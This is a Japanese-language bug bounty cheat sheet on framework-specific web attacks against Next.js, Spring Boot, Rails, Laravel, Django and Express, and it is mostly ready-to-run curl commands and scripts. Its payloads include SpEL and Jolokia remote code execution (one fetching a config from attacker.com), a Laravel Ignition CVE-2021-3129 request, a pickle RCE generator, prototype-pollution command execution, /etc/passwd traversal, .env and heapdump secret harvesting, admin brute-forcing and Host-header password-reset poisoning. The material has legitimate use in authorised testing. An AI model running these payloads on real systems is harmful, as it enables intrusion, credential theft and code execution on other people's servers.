# Framework-Specific Vulnerability Patterns

> PortSwigger Top 10 Web Hacking Techniques 2025: #7
> Bug Bounty Range: $1,000 - $25,000+

## Overview

フレームワーク固有の脆弱性パターンは、特定のWeb フレームワークのデフォルト設定、既知の機能、内部メカニズムに起因する。フレームワークを正確に特定できれば、既知の攻撃パターンを効率的に適用できる。

---

## フレームワーク検出手法（共通）

```bash
#!/bin/bash
TARGET="https://target.com"

echo "=== Server Headers ==="
curl -s -D - "$TARGET/" -o /dev/null | grep -i "server\|x-powered-by\|x-framework\|x-runtime"

echo "=== Cookie Names ==="
curl -s -D - "$TARGET/" -o /dev/null | grep -i "set-cookie"

echo "=== Error Page Fingerprinting ==="
curl -s "$TARGET/nonexistent-path-$(date +%s)" | head -30

echo "=== Common Framework Paths ==="
for path in \
  "/_next/data" \
  "/actuator/health" \
  "/rails/info" \
  "/.env" \
  "/telescope" \
  "/admin/" \
  "/api/debug" \
  "/graphql" \
  "/swagger-ui.html" \
  "/__debug__" \
  "/elmah.axd" \
  "/trace.axd"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$path")
  echo "  $path → HTTP $status"
done
```

---

## 1. Next.js

### 検出
```bash
# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-powered-by: Next.js"
curl -s -D - "https://target.com/" | grep -i "x-nextjs"

# /_next/static パスの存在
curl -s -o /dev/null -w "%{http_code}" "https://target.com/_next/static/"

# __NEXT_DATA__ スクリプトタグ
curl -s "https://target.com/" | grep -o "__NEXT_DATA__"

# バージョン特定
curl -s "https://target.com/" | grep -oP '"buildId":"[^"]*"'
curl -s "https://target.com/_next/static/" | grep -oP 'chunks/[a-f0-9]+'
```

### 1.1 内部キャッシュポイズニング

#### /_next/data/ キャッシュポイズニング
```bash
# /_next/data/ のパスを特定
BUILD_ID=$(curl -s "https://target.com/" | grep -oP '"buildId":"([^"]*)"' | cut -d'"' -f4)
echo "Build ID: $BUILD_ID"

# データエンドポイントの確認
curl -s "https://target.com/_next/data/$BUILD_ID/index.json"

# キャッシュポイズニングテスト
# X-Middleware-Preflight ヘッダーを使用して内部リライトを操作
curl -s "https://target.com/_next/data/$BUILD_ID/index.json" \
  -H "X-Middleware-Preflight: 1" \
  -H "x-nextjs-data: 1"

# RSC (React Server Components) キャッシュポイズニング
curl -s "https://target.com/" \
  -H "RSC: 1" \
  -H "Next-Router-State-Tree: %5B%22%22%5D" \
  -H "Next-Url: /admin"
```

#### X-Middleware-Preflight バイパス
```bash
# Middleware の認証チェックをバイパス
curl -s "https://target.com/admin" \
  -H "X-Middleware-Preflight: 1"

# x-middleware-rewrite ヘッダーの確認
curl -s -D - "https://target.com/admin" \
  -H "X-Middleware-Preflight: 1" | grep -i "x-middleware"
```

### 1.2 Server Actions CSRF
```bash
# Server Actions エンドポイントの特定
curl -s "https://target.com/" | grep -oP 'action="[^"]*"'

# Next-Action ヘッダーを使用した直接呼び出し
curl -X POST "https://target.com/" \
  -H "Content-Type: multipart/form-data; boundary=----" \
  -H "Next-Action: ACTION_ID_HERE" \
  --data-binary $'------\r\nContent-Disposition: form-data; name="1_action"\r\n\r\ndeleteAccount\r\n--------'
```

### 1.3 __NEXT_DATA__ 情報漏洩
```bash
# ページからNEXT_DATAを抽出
curl -s "https://target.com/" | \
  grep -oP '<script id="__NEXT_DATA__" type="application/json">[^<]*</script>' | \
  sed 's/<[^>]*>//g' | python3 -m json.tool

# 全ページの NEXT_DATA を収集
for page in "/" "/about" "/profile" "/settings" "/admin"; do
  echo "=== $page ==="
  curl -s "https://target.com$page" | \
    grep -oP '(?<=__NEXT_DATA__" type="application/json">)[^<]*' | \
    python3 -c "import sys,json; d=json.load(sys.stdin); print(json.dumps(d.get('props',{}), indent=2))" 2>/dev/null
done
```

### 1.4 Middleware バイパス
```bash
# _next/ prefix を利用したバイパス
# Next.js は _next/ で始まるリクエストを静的ファイルとして扱い、Middleware をスキップする場合がある
curl -s "https://target.com/_next/../admin"
curl -s "https://target.com/_next/%2e%2e/admin"

# 国際化ルーティングのバイパス
curl -s "https://target.com/en/../admin"
curl -s "https://target.com/fr/admin"
```

---

## 2. Spring Boot

### 検出
```bash
# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-application-context"

# Cookie 名
curl -s -D - "https://target.com/" | grep -i "JSESSIONID"

# エラーページ (Whitelabel Error Page)
curl -s "https://target.com/nonexistent" | grep -i "Whitelabel Error Page"

# Actuator
curl -s -o /dev/null -w "%{http_code}" "https://target.com/actuator"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/actuator/health"
```

### 2.1 /actuator 全エンドポイント
```bash
TARGET="https://target.com"

# 全 Actuator エンドポイントをスキャン
actuator_endpoints=(
  "/actuator"
  "/actuator/health"
  "/actuator/info"
  "/actuator/env"
  "/actuator/beans"
  "/actuator/conditions"
  "/actuator/configprops"
  "/actuator/mappings"
  "/actuator/metrics"
  "/actuator/scheduledtasks"
  "/actuator/httptrace"
  "/actuator/threaddump"
  "/actuator/heapdump"
  "/actuator/loggers"
  "/actuator/auditevents"
  "/actuator/shutdown"
  "/actuator/sessions"
  "/actuator/flyway"
  "/actuator/liquibase"
  "/actuator/caches"
  "/actuator/jolokia"
  "/actuator/prometheus"
  "/actuator/gateway/routes"
  # レガシーパス
  "/env"
  "/health"
  "/info"
  "/mappings"
  "/beans"
  "/dump"
  "/trace"
  "/heapdump"
  "/jolokia"
  # context-path バリエーション
  "/manage/actuator/health"
  "/management/actuator/health"
  "/admin/actuator/health"
)

for endpoint in "${actuator_endpoints[@]}"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$endpoint")
  if [ "$status" != "404" ] && [ "$status" != "000" ]; then
    echo "[FOUND] $endpoint → HTTP $status"
  fi
done
```

#### 高影響 Actuator エンドポイント
```bash
# /actuator/env - 環境変数（データベース認証情報、APIキー）
curl -s "https://target.com/actuator/env" | python3 -m json.tool

# /actuator/heapdump - JVMヒープダンプ（メモリ内の機密データ）
curl -s "https://target.com/actuator/heapdump" -o heapdump.bin
# ヒープダンプからパスワード等を抽出
strings heapdump.bin | grep -i "password\|secret\|key\|token"

# /actuator/mappings - 全URLマッピング（隠しエンドポイントの特定）
curl -s "https://target.com/actuator/mappings" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for context in data.get('contexts', {}).values():
    for mapping in context.get('mappings', {}).get('dispatcherServlets', {}).get('dispatcherServlet', []):
        print(mapping.get('predicate', 'N/A'))
"

# /actuator/gateway/routes - Spring Cloud Gatewayのルート情報
curl -s "https://target.com/actuator/gateway/routes" | python3 -m json.tool
```

### 2.2 SpEL インジェクション
```bash
# Spring Expression Language インジェクション
# パラメータにSpEL式を挿入
curl -s "https://target.com/api/search" \
  -d "query=\${7*7}"

curl -s "https://target.com/api/search" \
  -d "query=\${T(java.lang.Runtime).getRuntime().exec('id')}"

# エラーメッセージ内のSpEL評価
curl -s "https://target.com/api/data" \
  -H "Content-Type: application/json" \
  -d '{"field": "${T(java.lang.Runtime).getRuntime().exec(\"id\")}"}'

# Spring Cloud Function SpEL RCE
curl -X POST "https://target.com/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec('id')" \
  -d "test"
```

### 2.3 /jolokia 経由 RCE
```bash
# Jolokia エンドポイントの確認
curl -s "https://target.com/jolokia/list" | python3 -m json.tool | head -50

# MBean経由でのコマンド実行
curl -s "https://target.com/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/attacker.com!/logback.xml"

# Reloadable JNDI lookup (log4j style)
curl -s "https://target.com/jolokia/exec/java.lang:type=Runtime/exec/id"
```

### 2.4 H2 Console
```bash
# H2 Database Console（開発用、本番環境に残存する場合あり）
curl -s -o /dev/null -w "%{http_code}" "https://target.com/h2-console"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/h2-console/"

# デフォルト認証情報: sa / (空パスワード)
# JDBC URL: jdbc:h2:mem:testdb
```

---

## 3. Ruby on Rails

### 検出
```bash
# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-powered-by\|x-runtime\|x-request-id"

# Cookie 名
curl -s -D - "https://target.com/" | grep -i "_session"

# エラーページ
curl -s "https://target.com/nonexistent" | grep -i "routing error\|Action Controller"

# Rails 情報エンドポイント
curl -s -o /dev/null -w "%{http_code}" "https://target.com/rails/info"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/rails/info/routes"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/rails/info/properties"
```

### 3.1 Strong Parameters バイパス
```bash
# ネスト属性インジェクション
# 通常のリクエスト
curl -X POST "https://target.com/api/users" \
  -H "Content-Type: application/json" \
  -d '{"user": {"name": "test", "email": "test@example.com"}}'

# Strong Parameters バイパス（ネストされた属性）
curl -X POST "https://target.com/api/users" \
  -H "Content-Type: application/json" \
  -d '{"user": {"name": "test", "email": "test@example.com", "role_ids": [1], "admin": true}}'

# accepts_nested_attributes_for の悪用
curl -X PATCH "https://target.com/api/users/1" \
  -H "Content-Type: application/json" \
  -d '{"user": {"profile_attributes": {"id": 1, "admin": true}}}'

# type パラメータの操作（STI: Single Table Inheritance）
curl -X POST "https://target.com/api/users" \
  -H "Content-Type: application/json" \
  -d '{"user": {"name": "test", "type": "Admin"}}'
```

### 3.2 Active Storage 直接アクセス
```bash
# Active Storage の直接 URL アクセス
curl -s -o /dev/null -w "%{http_code}" "https://target.com/rails/active_storage/blobs/redirect/SIGNED_ID/filename"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/rails/active_storage/disk/ENCODED_KEY/filename"

# Blob ID の列挙（連番の場合）
for i in $(seq 1 100); do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/rails/active_storage/blobs/redirect/$i/file")
  if [ "$status" = "200" ] || [ "$status" = "302" ]; then
    echo "[FOUND] Blob ID $i → HTTP $status"
  fi
done
```

### 3.3 render file Path Traversal
```bash
# render file での Path Traversal
curl -s "https://target.com/download?file=../../../etc/passwd"
curl -s "https://target.com/download?file=....//....//....//etc/passwd"

# send_file の悪用
curl -s "https://target.com/export?path=/etc/passwd"
```

### 3.4 デシリアライゼーション
```bash
# Rails セッションCookieのデシリアライゼーション
# secret_key_base が漏洩している場合、任意のRubyオブジェクトをセッションに注入可能

# secret_key_base の探索
curl -s "https://target.com/rails/info/properties" | grep "secret"
# .env, config/secrets.yml, config/credentials.yml.enc のソースコード漏洩チェック
```

---

## 4. Laravel

### 検出
```bash
# Cookie 名
curl -s -D - "https://target.com/" | grep -i "laravel_session\|XSRF-TOKEN"

# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-powered-by"

# エラーページ
curl -s "https://target.com/nonexistent" | grep -i "laravel\|symfony\|whoops"
```

### 4.1 .env ファイル漏洩
```bash
# .env ファイルの直接アクセス
env_paths=(
  "/.env"
  "/.env.backup"
  "/.env.local"
  "/.env.production"
  "/.env.staging"
  "/.env.example"
  "/.env.save"
  "/.env.old"
  "/.env.bak"
  "/.env.dev"
  "/.env.swp"
  "/.env~"
)

for path in "${env_paths[@]}"; do
  resp=$(curl -s -o /dev/null -w "%{http_code}:%{size_download}" "https://target.com$path")
  status=$(echo $resp | cut -d: -f1)
  size=$(echo $resp | cut -d: -f2)
  if [ "$status" = "200" ] && [ "$size" -gt 10 ]; then
    echo "[CRITICAL] $path → HTTP $status (Size: $size bytes)"
  fi
done
```

### 4.2 Debug Mode 情報漏洩
```bash
# APP_DEBUG=true の場合、エラーページに詳細情報が表示される
# 意図的にエラーを発生させる
curl -s "https://target.com/api/nonexistent" | grep -i "whoops\|stack trace\|exception"

# 型不一致エラー
curl -X POST "https://target.com/api/users/abc" \
  -H "Content-Type: application/json" \
  -d '{"invalid": true}'

# SQLエラーの誘発
curl -s "https://target.com/api/users?id=1'" | grep -i "SQLSTATE\|query\|syntax"
```

### 4.3 Telescope 情報漏洩
```bash
# Laravel Telescope（デバッグダッシュボード）
telescope_paths=(
  "/telescope"
  "/telescope/requests"
  "/telescope/commands"
  "/telescope/schedule"
  "/telescope/jobs"
  "/telescope/exceptions"
  "/telescope/logs"
  "/telescope/dumps"
  "/telescope/queries"
  "/telescope/models"
  "/telescope/events"
  "/telescope/mail"
  "/telescope/notifications"
  "/telescope/cache"
  "/telescope/redis"
  "/telescope/gates"
  "/telescope/views"
)

for path in "${telescope_paths[@]}"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com$path")
  if [ "$status" != "404" ] && [ "$status" != "403" ]; then
    echo "[FOUND] $path → HTTP $status"
  fi
done
```

### 4.4 暗号化Cookie デシリアライゼーション
```bash
# APP_KEY が漏洩している場合、暗号化Cookieを偽造可能
# APP_KEY の探索先:
# - .env ファイル
# - ソースコードリポジトリ
# - エラーページの環境変数表示
# - /actuator/env (Spring との併存環境)

# Cookieのデコード（APP_KEY が判明している場合）
python3 -c "
import base64
import json

# Laravel の暗号化 Cookie をデコード
cookie = 'ENCRYPTED_COOKIE_VALUE_HERE'
decoded = base64.b64decode(cookie)
data = json.loads(decoded)
print('IV:', data.get('iv'))
print('Value:', data.get('value'))
print('MAC:', data.get('mac'))
# APP_KEY があれば復号 → 改竄 → 再暗号化が可能
"
```

### 4.5 Ignition RCE
```bash
# Laravel Ignition (Debug ページ) の脆弱性
# CVE-2021-3129: ファイル操作 → RCE
curl -X POST "https://target.com/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{
    "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
    "parameters": {
      "variableName": "test",
      "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
    }
  }'

# _ignition/health-check エンドポイント
curl -s "https://target.com/_ignition/health-check"

# _ignition/share-report（情報漏洩）
curl -s "https://target.com/_ignition/share-report"
```

---

## 5. Django

### 検出
```bash
# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-frame-options\|csrftoken"

# Cookie 名
curl -s -D - "https://target.com/" | grep -i "csrftoken\|sessionid\|django"

# エラーページ（DEBUG=True の場合）
curl -s "https://target.com/nonexistent" | grep -i "django\|traceback\|using the URLconf"

# Admin パネル
curl -s -o /dev/null -w "%{http_code}" "https://target.com/admin/"
curl -s -o /dev/null -w "%{http_code}" "https://target.com/admin/login/"
```

### 5.1 DEBUG=True 情報漏洩
```bash
# DEBUG=True の確認
curl -s "https://target.com/nonexistent-$(date +%s)" | grep -c "Traceback\|INSTALLED_APPS\|urlpatterns"

# 情報漏洩の内容:
# - 全URLパターン（urlconf）
# - インストール済みアプリケーション
# - データベース設定
# - テンプレートパス
# - ミドルウェア一覧
# - 環境変数
# - SQLクエリログ

# 意図的にエラーを発生させる
curl -s "https://target.com/api/data?id=invalid"
curl -s "https://target.com/api/data" -X POST -d "malformed"
```

### 5.2 /admin/ ブルートフォース
```bash
# Django Admin の存在確認
curl -s "https://target.com/admin/login/" | grep -i "django administration"

# デフォルト認証情報テスト
curl -s "https://target.com/admin/login/" \
  -c /tmp/django_cookies.txt
CSRF=$(grep csrftoken /tmp/django_cookies.txt | awk '{print $NF}')

curl -X POST "https://target.com/admin/login/" \
  -b /tmp/django_cookies.txt \
  -H "X-CSRFToken: $CSRF" \
  -d "username=admin&password=admin&csrfmiddlewaretoken=$CSRF"

# ユーザー列挙（応答差異）
for user in admin administrator root django superuser; do
  resp=$(curl -s -X POST "https://target.com/admin/login/" \
    -b /tmp/django_cookies.txt \
    -H "X-CSRFToken: $CSRF" \
    -d "username=$user&password=wrong&csrfmiddlewaretoken=$CSRF" \
    -w "%{http_code}")
  echo "User: $user → $resp"
done
```

### 5.3 ALLOWED_HOSTS バイパス
```bash
# Host ヘッダーインジェクション
# ALLOWED_HOSTS が ['*'] または不適切に設定されている場合
curl -s "https://target.com/" -H "Host: evil.com"
curl -s "https://target.com/" -H "Host: target.com:evil@attacker.com"
curl -s "https://target.com/" -H "Host: target.com\r\nX-Injected: true"

# パスワードリセットでの悪用（Host ヘッダーポイズニング）
curl -X POST "https://target.com/accounts/password/reset/" \
  -H "Host: attacker.com" \
  -d "email=victim@target.com&csrfmiddlewaretoken=$CSRF"
```

### 5.4 Pickle デシリアライゼーション
```python
#!/usr/bin/env python3
"""Django Pickle Deserialization PoC generator"""
import pickle
import base64
import os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('id',))

# Django のセッションバックエンドが PickleSerializer を使用している場合
# (Django 1.6以降はデフォルトで JSONSerializer だが、手動で変更されている場合あり)
payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(f"Pickle payload (base64): {payload}")
print("Set this as the session cookie value if PickleSerializer is in use")
```

---

## 6. Express.js / Node.js

### 検出
```bash
# ヘッダー
curl -s -D - "https://target.com/" | grep -i "x-powered-by: Express"

# エラーページ
curl -s "https://target.com/nonexistent" | grep -i "Cannot GET\|express\|node"

# package.json（公開されている場合）
curl -s "https://target.com/package.json"
```

### 6.1 Prototype Pollution
```bash
# JSON ボディ経由の Prototype Pollution
curl -X POST "https://target.com/api/merge" \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'

curl -X POST "https://target.com/api/merge" \
  -H "Content-Type: application/json" \
  -d '{"constructor": {"prototype": {"isAdmin": true}}}'

# クエリパラメータ経由
curl -s "https://target.com/api/search?__proto__[isAdmin]=true"
curl -s "https://target.com/api/search?constructor[prototype][isAdmin]=true"

# Prototype Pollution → RCE (child_process)
curl -X POST "https://target.com/api/data" \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"shell": "/proc/self/exe", "argv0": "console.log(require(\"child_process\").execSync(\"id\").toString())//", "NODE_OPTIONS": "--require /proc/self/cmdline"}}'

# Prototype Pollution → XSS (テンプレートエンジン経由)
curl -X POST "https://target.com/api/settings" \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"block": {"type": "Text", "line": "process.mainModule.require(\"child_process\").execSync(\"id\")"}}}'
```

### 6.2 path.join() 正規化バイパス
```bash
# Node.js の path.join() は URL エンコードされた文字をデコードしない
# ミドルウェアとのパース差異を利用

# パストラバーサル
curl -s "https://target.com/static/..%2f..%2f..%2fetc%2fpasswd"
curl -s "https://target.com/files/..%5c..%5c..%5cetc%5cpasswd"

# Null byte (古いNode.js)
curl -s "https://target.com/files/sensitive.txt%00.jpg"
```

### 6.3 依存関係の脆弱性
```bash
# package.json / package-lock.json が公開されている場合
curl -s "https://target.com/package.json" | python3 -c "
import sys, json
data = json.load(sys.stdin)
deps = {**data.get('dependencies', {}), **data.get('devDependencies', {})}
for name, version in deps.items():
    print(f'{name}@{version}')
" 2>/dev/null

# 既知の脆弱な依存関係チェック
# lodash < 4.17.21: Prototype Pollution
# express < 4.17.3: Open Redirect
# jsonwebtoken < 9.0.0: Algorithm confusion
# axios < 1.6.0: SSRF
```

---

## 総合テスト手順テンプレート

```
Phase 1: フレームワーク特定
  [ ] サーバーヘッダー分析
  [ ] Cookie名分析
  [ ] エラーページ分析
  [ ] 共通パスの存在確認
  [ ] ソースコード内のフレームワーク痕跡

Phase 2: フレームワーク固有スキャン
  [ ] 該当フレームワークの全テストケースを実行
  [ ] デバッグ/開発モードの確認
  [ ] 管理画面の存在確認
  [ ] 設定ファイルの公開確認

Phase 3: 既知CVEの確認
  [ ] フレームワークバージョンの特定
  [ ] 該当バージョンの既知CVEリスト確認
  [ ] PoC の存在確認と適用

Phase 4: 影響評価
  [ ] 情報漏洩の範囲
  [ ] 認証バイパスの可能性
  [ ] RCE の可能性
  [ ] データアクセスの範囲
```

---

## Bug Bounty レポートテンプレート

```
Title: [Framework] [Vulnerability Type] on [endpoint]

Severity: [Low-Critical] (CVSS X.X)

Description:
The application uses [Framework] version [X.X.X]. The endpoint [URL]
is vulnerable to [vulnerability type] due to [root cause].

Framework Detection:
- [Header/Cookie/Path that identified the framework]
- Version: [if determined]

Steps to Reproduce:
1. [Step-by-step instructions]
2. [Include HTTP requests]
3. [Expected vs actual behavior]

Impact:
- [Specific impact]

Remediation:
- [Framework-specific fix]
- [Configuration change needed]
- [Version upgrade if applicable]
```
